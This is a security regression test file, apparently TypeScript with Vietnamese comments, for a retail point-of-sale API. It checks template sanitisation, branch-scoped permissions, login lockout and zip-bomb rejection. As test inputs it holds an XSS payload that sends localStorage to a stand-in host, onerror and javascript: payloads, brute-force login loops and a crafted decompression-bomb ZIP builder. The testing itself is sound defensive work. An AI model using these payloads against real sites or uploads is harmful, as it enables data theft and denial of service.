/* eslint-disable @typescript-eslint/no-explicit-any -- test đọc JSON trả về */
/**
 * Rà bảo mật 04/12/2026 (CR-046): mẫu in, sửa người dùng vượt chi nhánh, tự nâng quyền, vai trò dùng chung, hóa đơn offline
 * (thu ngân / lùi ngày), đồng bộ danh mục chi nhánh khác, tạm khóa đăng nhập theo IP, quỹ bị phân quyền, file Excel "bom nén".
 */
import { randomUUID } from 'node:crypto'
import { deflateRawSync } from 'node:zlib'
import ExcelJS from 'exceljs'
import { afterAll, beforeAll, describe, expect, it } from 'vitest'
import { computeInvoice } from '@kiot/domain-core'
import { assertXlsxSafe } from '../src/modules/platform'
import { bootApp, type Call, type TestApp } from './helpers'

let T: TestApp
let admin: string
let manager: string
const PW = 'mat-khau-8'
const A = (extra: Partial<Call> = {}): Call => ({ token: admin, branch: T.ids.b1, ...extra })
const M = (extra: Partial<Call> = {}): Call => ({ token: manager, branch: T.ids.b1, ...extra })
const q = (s: string, p: unknown[] = []) => T.t.pool.query(s, p).then((r) => r.rows)
const ok = (r: { status: number; body: any }, status = 201) => {
  expect(r.status, JSON.stringify(r.body)).toBe(status)
  return r.body
}
let uSeq = 0
/** Chủ cửa hàng tạo người dùng với vai trò theo chi nhánh. */
const mkUser = async (branchRoles: { branchId: string; roleId: string; overrides?: any[] }[]) => {
  const username = `bm${++uSeq}${randomUUID().slice(0, 4)}`
  const r = ok(
    await T.api('POST', '/api/v1/platform/users', {
      ...A(),
      body: { username, password: PW, displayName: `BM ${uSeq}`, branchRoles },
    }),
  )
  return { id: r.id as string, username, token: async () => ok(await T.login(username, PW), 200).accessToken }
}

beforeAll(async () => {
  T = await bootApp()
  admin = await T.token('admin')
  manager = await T.token('quanly')
}, 180_000)
afterAll(async () => T?.close())

describe('Mẫu in — chỉ sửa mẫu của chi nhánh mình, lọc mã chạy được', () => {
  const PT = '/api/v1/platform/print-templates'
  it('quản lý CN1: không tạo mẫu dùng chung / mẫu CN2; mẫu CN1 được tạo nhưng bỏ <script>, on…', async () => {
    const shared = await T.api('POST', PT, {
      ...M(),
      body: { docType: 'HD', name: 'Chung', paperSize: 'K80', html: '<b>x</b>' },
    })
    expect(shared.status).toBe(403)
    const other = await T.api('POST', PT, {
      ...M(),
      body: { docType: 'HD', name: 'CN2', paperSize: 'K80', html: '<b>x</b>', branchId: T.ids.b2 },
    })
    expect(other.status).toBe(403)
    const mine = ok(
      await T.api('POST', PT, {
        ...M(),
        body: {
          docType: 'HD',
          name: 'CN1',
          paperSize: 'K80',
          branchId: T.ids.b1,
          html: '<b onclick="x()">{Ma_Chung_Tu}</b><script>fetch("//x?"+localStorage.k)</script><img src=x onerror=alert(1)>',
        },
      }),
    )
    expect(mine.html).toBe('<b>{Ma_Chung_Tu}</b><img src=x>')
    // Sửa cũng lọc.
    const upd = ok(
      await T.api('PUT', `${PT}/${mine.id}`, {
        ...M(),
        body: { html: '<a href="javascript:alert(1)">a</a>' },
      }),
      200,
    )
    expect(upd.html).toBe('<a>a</a>')
  })

  it('mẫu dùng chung (Chủ cửa hàng tạo) / mẫu CN2: quản lý CN1 không sửa, không đặt lại, không xem mẫu CN2', async () => {
    const shared = ok(
      await T.api('POST', PT, { ...A(), body: { docType: 'TH', name: 'Chung TH', paperSize: 'K80' } }),
    )
    expect((await T.api('PUT', `${PT}/${shared.id}`, { ...M(), body: { html: '<i>x</i>' } })).status).toBe(
      403,
    )
    expect((await T.api('POST', `${PT}/${shared.id}/reset`, M())).status).toBe(403)
    const cn2 = ok(
      await T.api('POST', PT, {
        ...A(),
        body: { docType: 'TH', name: 'TH CN2', paperSize: 'K80', branchId: T.ids.b2 },
      }),
    )
    expect((await T.api('PUT', `${PT}/${cn2.id}`, { ...M(), body: { name: 'đổi' } })).status).toBe(403)
    expect((await T.api('GET', `${PT}/${cn2.id}`, M())).status).toBe(403)
    expect((await T.api('GET', `${PT}?branchId=${T.ids.b2}`, M())).status).toBe(403)
    // Chủ cửa hàng sửa được.
    ok(await T.api('PUT', `${PT}/${shared.id}`, { ...A(), body: { name: 'Chung TH 2' } }), 200)
  })
})

describe('Người dùng — không sửa vượt chi nhánh, không tự nâng quyền', () => {
  it('quản lý CN1 không đặt lại mật khẩu / khóa người làm thêm ở CN2; người chỉ ở CN1 thì được', async () => {
    const both = await mkUser([
      { branchId: T.ids.b1, roleId: T.ids.roles['Thu ngân']! },
      { branchId: T.ids.b2, roleId: T.ids.roles['Quản lý chi nhánh']! },
    ])
    const r = await T.api('PUT', `/api/v1/platform/users/${both.id}`, {
      ...M(),
      body: { password: 'chiem-tai-khoan' },
    })
    expect(r.status).toBe(403)
    expect(r.body.code).toBe('BRANCH_SCOPE_DENIED')
    expect((await T.api('POST', `/api/v1/platform/users/${both.id}/deactivate`, M())).status).toBe(403)
    expect((await T.login(both.username, 'chiem-tai-khoan')).status).toBe(401)

    const only1 = await mkUser([{ branchId: T.ids.b1, roleId: T.ids.roles['Thu ngân']! }])
    ok(
      await T.api('PUT', `/api/v1/platform/users/${only1.id}`, {
        ...M(),
        body: { password: 'mat-khau-moi' },
      }),
      200,
    )
    expect((await T.login(only1.username, 'mat-khau-moi')).status).toBe(200)
  })

  it('không tự phân quyền cho mình; không cấp vai trò / quyền lẻ mà mình không có', async () => {
    const self = await T.api('PUT', `/api/v1/platform/users/${T.ids.manager}/branch-roles`, {
      ...M(),
      body: [
        {
          branchId: T.ids.b1,
          roleId: T.ids.roles['Quản lý chi nhánh'],
          overrides: [{ key: 'platform.settings.update', granted: true }],
        },
      ],
    })
    expect(self.status).toBe(403)
    const u = await mkUser([{ branchId: T.ids.b1, roleId: T.ids.roles['Thu ngân']! }])
    const big = await T.api('PUT', `/api/v1/platform/users/${u.id}/branch-roles`, {
      ...M(),
      body: [{ branchId: T.ids.b1, roleId: T.ids.roles['Quản trị'] }],
    })
    expect(big.status).toBe(403)
    expect(big.body.details.keys).toContain('platform.settings.update')
    const ov = await T.api('PUT', `/api/v1/platform/users/${u.id}/branch-roles`, {
      ...M(),
      body: [
        {
          branchId: T.ids.b1,
          roleId: T.ids.roles['Thu ngân'],
          overrides: [{ key: 'platform.role.update', granted: true }],
        },
      ],
    })
    expect(ov.status).toBe(403)
    // Quyền mình có thì cấp được.
    ok(
      await T.api('PUT', `/api/v1/platform/users/${u.id}/branch-roles`, {
        ...M(),
        body: [
          {
            branchId: T.ids.b1,
            roleId: T.ids.roles['Thu ngân'],
            overrides: [{ key: 'inventory.transfer.view', granted: true }],
          },
        ],
      }),
      200,
    )
    // Tạo người dùng mới với vai trò lớn hơn mình → chặn.
    const mk = await T.api('POST', '/api/v1/platform/users', {
      ...M(),
      body: {
        username: `bmqt${randomUUID().slice(0, 6)}`,
        password: PW,
        displayName: 'QT',
        branchRoles: [{ branchId: T.ids.b1, roleId: T.ids.roles['Quản trị'] }],
      },
    })
    expect(mk.status).toBe(403)
  })

  it('mật khẩu mới tối thiểu 8 ký tự', async () => {
    const r = await T.api('POST', '/api/v1/platform/users', {
      ...A(),
      body: {
        username: `bmngan${randomUUID().slice(0, 4)}`,
        password: '1234567',
        displayName: 'Ngắn',
        branchRoles: [{ branchId: T.ids.b1, roleId: T.ids.roles['Thu ngân'] }],
      },
    })
    expect(r.status).toBe(400)
  })
})

describe('Vai trò dùng chung — chỉ sửa khi có quyền ở mọi chi nhánh đang dùng', () => {
  it('quản trị CN1: sửa vai trò chỉ dùng ở CN1 được; vai trò có người dùng ở CN2 thì không; không thêm quyền mình không có', async () => {
    const qt = await mkUser([
      {
        branchId: T.ids.b1,
        roleId: T.ids.roles['Quản trị']!,
        overrides: [{ key: 'cost.view', granted: false }],
      },
    ])
    const tok = await qt.token()
    const R = (extra: Partial<Call> = {}): Call => ({ token: tok, branch: T.ids.b1, ...extra })
    // Vai trò mới chỉ dùng ở CN1.
    const role = ok(
      await T.api('POST', '/api/v1/platform/roles', {
        ...R(),
        body: { name: `VT ${randomUUID().slice(0, 4)}`, permissions: ['sales.invoice.view'] },
      }),
    )
    expect(
      (
        await T.api('POST', '/api/v1/platform/roles', {
          ...R(),
          body: { name: `VT2 ${randomUUID().slice(0, 4)}`, permissions: ['cost.view'] },
        })
      ).status,
    ).toBe(403)
    await mkUser([{ branchId: T.ids.b1, roleId: role.id }])
    ok(
      await T.api('PUT', `/api/v1/platform/roles/${role.id}`, {
        ...R(),
        body: { permissions: ['sales.invoice.view', 'sales.invoice.create'] },
      }),
      200,
    )
    const noCost = await T.api('PUT', `/api/v1/platform/roles/${role.id}`, {
      ...R(),
      body: { permissions: ['sales.invoice.view', 'cost.view'] },
    })
    expect(noCost.status).toBe(403)
    // Có người dùng vai trò ở CN2 → không sửa được nữa.
    await mkUser([{ branchId: T.ids.b2, roleId: role.id }])
    const r = await T.api('PUT', `/api/v1/platform/roles/${role.id}`, {
      ...R(),
      body: { name: 'Đổi tên' },
    })
    expect(r.status).toBe(403)
    expect(r.body.code).toBe('BRANCH_SCOPE_DENIED')
    // Chủ cửa hàng sửa được.
    ok(await T.api('PUT', `/api/v1/platform/roles/${role.id}`, { ...A(), body: { name: 'Đổi tên' } }), 200)
  })
})

describe('Hóa đơn offline — thu ngân phải là người trên máy, giờ bán không lùi trước lúc có máy', () => {
  let pos: string
  let dev: { id: string; code: string }
  let productId: string
  let seq = 0
  const item = (o: { cashierId?: string; soldAt?: Date } = {}) => {
    const r = computeInvoice({
      lines: [{ qty: '1', unitPrice: '10000', vatRate: '0' }],
      taxMode: 'NONE',
      cashRounding: 'NONE',
    })
    const n = ++seq
    const soldAt = o.soldAt ?? new Date()
    return {
      clientUuid: randomUUID(),
      deviceSeq: n,
      code: `HDO-${dev.code}-${String(n).padStart(6, '0')}`,
      deviceSoldAt: soldAt.toISOString(),
      clockOffsetMs: 0,
      clockSampledAt: new Date(soldAt.getTime() - 60_000).toISOString(),
      monotonicElapsedMs: 60_000,
      catalogTxid: '1',
      ...(o.cashierId ? { cashierId: o.cashierId } : {}),
      invoice: {
        customerId: null,
        lines: [{ productId, qty: '1', unitPrice: '10000', basePrice: '10000', vatRate: '0' }],
        payments: [{ method: 'CASH', amount: r.payable.toString() }],
        taxMode: 'NONE',
        cashRounding: 'NONE',
        computed: {
          payable: r.payable.toString(),
          total: r.total.toString(),
          preTaxTotal: r.preTaxTotal.toString(),
          vatTotal: r.vatTotal.toString(),
        },
      },
    }
  }
  const send = async (...items: unknown[]) =>
    ok(
      await T.api('POST', '/api/v1/sync/offline-invoices', { token: pos, branch: T.ids.b1, body: { items } }),
      200,
    )

  beforeAll(async () => {
    const cat = ok(
      await T.api('POST', '/api/v1/catalog/categories', { ...A(), body: { name: 'Nhóm BM' } }),
    ).id
    productId = ok(
      await T.api('POST', '/api/v1/catalog/products', {
        ...A(),
        body: { name: 'Hàng BM', categoryId: cat, unitName: 'Cái', basePrice: '10000' },
      }),
    ).id
    const cashier = await T.token('thungan')
    const s = ok(
      await T.api('POST', '/api/v1/auth/pos-session', {
        token: cashier,
        body: { installId: randomUUID(), branchId: T.ids.b1 },
      }),
      200,
    )
    pos = s.accessToken
    dev = s.device
  })

  it('ghi tên Chủ cửa hàng làm thu ngân → "cần xem", hóa đơn ghi theo người gửi', async () => {
    const [r] = await send(item({ cashierId: T.ids.admin }))
    expect(r.status).toBe('ACCEPTED')
    expect(r.warnings.map((w: any) => w.code)).toContain('CASHIER_UNVERIFIED')
    const inv = (await q(`SELECT created_by FROM invoices WHERE id = $1`, [r.invoiceId]))[0]
    expect(inv.created_by).toBe(T.ids.cashier)
    // Chính người đang đăng nhập → không cờ.
    const [r2] = await send(item({ cashierId: T.ids.cashier }))
    expect(r2.warnings.map((w: any) => w.code)).not.toContain('CASHIER_UNVERIFIED')
  })

  it('giờ bán trước lúc máy được đăng ký / cũ hơn 7 ngày → nghi sai giờ, ghi theo giờ nhận', async () => {
    // Máy mới riêng cho kịch bản giờ bán (không lẫn với hóa đơn "bây giờ" của kịch bản trên).
    const s = ok(
      await T.api('POST', '/api/v1/auth/pos-session', {
        token: await T.token('thungan'),
        body: { installId: randomUUID(), branchId: T.ids.b1 },
      }),
      200,
    )
    pos = s.accessToken
    dev = s.device
    seq = 0
    const [r] = await send(item({ soldAt: new Date(Date.now() - 3 * 24 * 3600_000) }))
    expect(r.clockSuspect).toBe(true)
    expect(Math.abs(new Date(r.txnTime).getTime() - Date.now())).toBeLessThan(5 * 60_000)
    await q(`UPDATE devices SET created_at = now() - interval '30 days' WHERE id = $1`, [dev.id])
    const [old] = await send(item({ soldAt: new Date(Date.now() - 10 * 24 * 3600_000) }))
    expect(old.clockSuspect).toBe(true)
    const [fine] = await send(item({ soldAt: new Date(Date.now() - 2 * 24 * 3600_000) }))
    expect(fine.clockSuspect).toBe(false)
  })
})

describe('Đồng bộ danh mục — không đọc dữ liệu chi nhánh không làm việc', () => {
  it('trang quản lý gửi mã máy CN2 (không kèm X-Branch-Id) → chặn', async () => {
    const adminPos = await T.token('admin')
    const d2 = ok(
      await T.api('POST', '/api/v1/auth/pos-session', {
        token: adminPos,
        body: { installId: randomUUID(), branchId: T.ids.b2 },
      }),
      200,
    ).device
    const r = await T.api('POST', '/api/v1/sync/sessions', { token: manager, body: { deviceId: d2.id } })
    expect(r.status).toBe(403)
    expect(r.body.code).toBe('BRANCH_SCOPE_DENIED')
    // Chủ cửa hàng mở phiên được; quản lý CN1 không đọc được phiên đó.
    const s = ok(await T.api('POST', '/api/v1/sync/sessions', { token: admin, body: { deviceId: d2.id } }))
    const ch = await T.api('GET', `/api/v1/sync/sessions/${s.sessionId}/changes?entity=customers`, {
      token: manager,
    })
    expect(ch.status).toBe(403)
  })
})

describe('Tạm khóa đăng nhập theo nơi đăng nhập (IP)', () => {
  const at = (ip: string, u: string, p = 'sai-mat-khau') =>
    T.api('POST', '/api/v1/auth/login', {
      body: { username: u, password: p },
      headers: { 'cf-connecting-ip': ip },
    })
  it('sai 5 lần từ 1 nơi chỉ khóa nơi đó; nơi khác vẫn vào; 1 nơi dò nhiều tài khoản → khóa nơi đó', async () => {
    const u = await mkUser([{ branchId: T.ids.b1, roleId: T.ids.roles['Thu ngân']! }])
    for (let i = 0; i < 5; i++) expect((await at('203.0.113.7', u.username)).status).toBe(401)
    expect((await at('203.0.113.7', u.username, PW)).body.code).toBe('LOGIN_LOCKED')
    expect((await at('198.51.100.9', u.username, PW)).status).toBe(200)
    const ip = (
      await q(`SELECT ip FROM audit_logs WHERE action = 'LOGIN' AND entity_code = $1`, [u.username])
    )[0]
    expect(ip.ip).toBe('198.51.100.9')

    const v = await mkUser([{ branchId: T.ids.b1, roleId: T.ids.roles['Thu ngân']! }])
    for (let i = 0; i < 30; i++) await at('203.0.113.50', `khong-co-${i % 10}`)
    expect((await at('203.0.113.50', v.username, PW)).body.code).toBe('LOGIN_LOCKED')
    expect((await at('203.0.113.51', v.username, PW)).status).toBe(200)
  })
})

describe('Vòng 2 — xem người dùng, tự đổi mật khẩu, khóa đăng nhập', () => {
  it('quản lý CN1 không xem được người chỉ làm ở CN2 / nơi đăng nhập của Chủ cửa hàng; không tự đặt mật khẩu không cần mật khẩu cũ', async () => {
    const only2 = await mkUser([{ branchId: T.ids.b2, roleId: T.ids.roles['Thu ngân']! }])
    const in1 = await mkUser([{ branchId: T.ids.b1, roleId: T.ids.roles['Thu ngân']! }])
    expect((await T.api('GET', `/api/v1/platform/users/${only2.id}`, M())).status).toBe(404)
    expect((await T.api('GET', `/api/v1/platform/users/${only2.id}/sessions`, M())).status).toBe(404)
    expect(
      (
        await T.api('POST', `/api/v1/platform/users/${only2.id}/copy`, {
          ...M(),
          body: { username: `bmc${randomUUID().slice(0, 4)}`, password: PW, displayName: 'Chép' },
        })
      ).status,
    ).toBe(404)
    ok(await T.api('GET', `/api/v1/platform/users/${in1.id}`, M()), 200)
    ok(await T.api('GET', `/api/v1/platform/users/${only2.id}`, A()), 200)
    expect((await T.api('GET', `/api/v1/platform/users/${T.ids.admin}/sessions`, M())).status).toBe(403)
    const self = await T.api('PUT', `/api/v1/platform/users/${T.ids.manager}`, {
      ...M(),
      body: { password: 'mat-khau-moi-1' },
    })
    expect(self.status).toBe(403)
    expect((await T.login('quanly')).status).toBe(200)
  })

  const at = (ip: string, u: string, p = 'sai-mat-khau') =>
    T.api('POST', '/api/v1/auth/login', {
      body: { username: u, password: p },
      headers: { 'cf-connecting-ip': ip },
    })
  it('người lạ gõ sai 20 lần từ nhiều nơi: nơi quen vẫn vào, nơi lạ bị khóa', async () => {
    const u = await mkUser([{ branchId: T.ids.b1, roleId: T.ids.roles['Thu ngân']! }])
    expect((await at('203.0.113.80', u.username, PW)).status).toBe(200)
    for (let i = 0; i < 20; i++) expect((await at(`198.51.100.${10 + (i % 5)}`, u.username)).status).toBe(401)
    expect((await at('203.0.113.99', u.username, PW)).body.code).toBe('LOGIN_LOCKED')
    expect((await at('203.0.113.80', u.username, PW)).status).toBe(200)
  })
  it('IP nội bộ (cả cửa hàng chung 1 địa chỉ): không khóa mọi tài khoản theo IP', async () => {
    const v = await mkUser([{ branchId: T.ids.b1, roleId: T.ids.roles['Thu ngân']! }])
    for (let i = 0; i < 30; i++) await at('192.168.1.20', `khong-co-noi-bo-${i % 10}`)
    expect((await at('192.168.1.20', v.username, PW)).status).toBe(200)
  })
})

describe('Sổ quỹ — tài khoản bị phân quyền', () => {
  it('người không có tên trong tài khoản: không xem, không hủy phiếu của tài khoản đó', async () => {
    const bank = ok(
      await T.api('POST', '/api/v1/cashbook/funds', {
        ...A(),
        body: {
          type: 'BANK',
          name: `NH BM ${randomUUID().slice(0, 4)}`,
          branchIds: [T.ids.b1],
          restrictUsers: true,
          userIds: [T.ids.admin],
        },
      }),
    )
    const types = ok(await T.api('GET', '/api/v1/cashbook/voucher-types?direction=IN', A()), 200)
    const doc = ok(
      await T.api('POST', '/api/v1/cashbook/cash-docs', {
        ...A(),
        headers: { 'idempotency-key': randomUUID() },
        body: {
          docType: 'PT',
          fundId: bank.id,
          voucherTypeId: (types.items ?? types)[0].id,
          amount: '10000',
          payerPayeeName: 'Khác',
        },
      }),
    )
    const id = (doc.docId ?? doc.id) as string
    expect((await T.api('GET', `/api/v1/cashbook/cash-docs/${id}`, M())).status).toBe(403)
    const c = await T.api('POST', `/api/v1/cashbook/cash-docs/${id}/cancel`, {
      ...M(),
      headers: { 'idempotency-key': randomUUID() },
      body: { reason: 'thử' },
    })
    expect(c.status).toBe(403)
    expect((await T.api('GET', `/api/v1/cashbook/cash-docs/${id}`, A())).status).toBe(200)
  })
})

describe('File Excel "bom nén"', () => {
  /** ZIP tối giản: mỗi mục chứa `content`, khai dung lượng giải nén `size` (mặc định = đúng). */
  const zip = (size: number | null, entries = 1, content = Buffer.from('x')) => {
    const data = deflateRawSync(content)
    size ??= content.length
    const locals: Buffer[] = []
    const cens: Buffer[] = []
    let off = 0
    for (let i = 0; i < entries; i++) {
      const name = Buffer.from(`f${i}.xml`)
      const lh = Buffer.alloc(30)
      lh.writeUInt32LE(0x04034b50, 0)
      lh.writeUInt16LE(8, 8)
      lh.writeUInt32LE(data.length, 18)
      lh.writeUInt32LE(size, 22)
      lh.writeUInt16LE(name.length, 26)
      const ch = Buffer.alloc(46)
      ch.writeUInt32LE(0x02014b50, 0)
      ch.writeUInt16LE(8, 10)
      ch.writeUInt32LE(data.length, 20)
      ch.writeUInt32LE(size, 24)
      ch.writeUInt16LE(name.length, 28)
      ch.writeUInt32LE(off, 42)
      locals.push(lh, name, data)
      cens.push(ch, name)
      off += lh.length + name.length + data.length
    }
    const cen = Buffer.concat(cens)
    const end = Buffer.alloc(22)
    end.writeUInt32LE(0x06054b50, 0)
    end.writeUInt16LE(entries, 8)
    end.writeUInt16LE(entries, 10)
    end.writeUInt32LE(cen.length, 12)
    end.writeUInt32LE(off, 16)
    return Buffer.concat([...locals, cen, end])
  }
  it('khai giải nén > 200 MB → chặn; tệp không phải ZIP → báo sai định dạng; tệp nhỏ → qua', () => {
    expect(() => assertXlsxSafe(zip(150 * 1024 * 1024, 2))).toThrow(/quá lớn/)
    expect(() => assertXlsxSafe(Buffer.from('không phải excel'))).toThrow(/định dạng/)
    expect(() => assertXlsxSafe(zip(null, 3, Buffer.alloc(1000, 'a')))).not.toThrow()
  })
  it('khai gian kích thước nhỏ nhưng giải ra lớn → chặn, không giải hết', () => {
    // 50 MB số 0 nén còn ~50 KB; khai 1 KB.
    expect(() => assertXlsxSafe(zip(1024, 1, Buffer.alloc(50 * 1024 * 1024)))).toThrow(/quá lớn/)
    expect(() => assertXlsxSafe(zip(1024, 1, Buffer.alloc(100)))).toThrow(/định dạng/)
  })
  it('file Excel thật (ExcelJS) vẫn qua', async () => {
    const wb = new ExcelJS.Workbook()
    const ws = wb.addWorksheet('Hàng')
    for (let i = 0; i < 500; i++) ws.addRow([`SP${i}`, `Hàng ${i}`, 1000 + i])
    const buf = Buffer.from(await wb.xlsx.writeBuffer())
    expect(() => assertXlsxSafe(buf)).not.toThrow()
  })
})
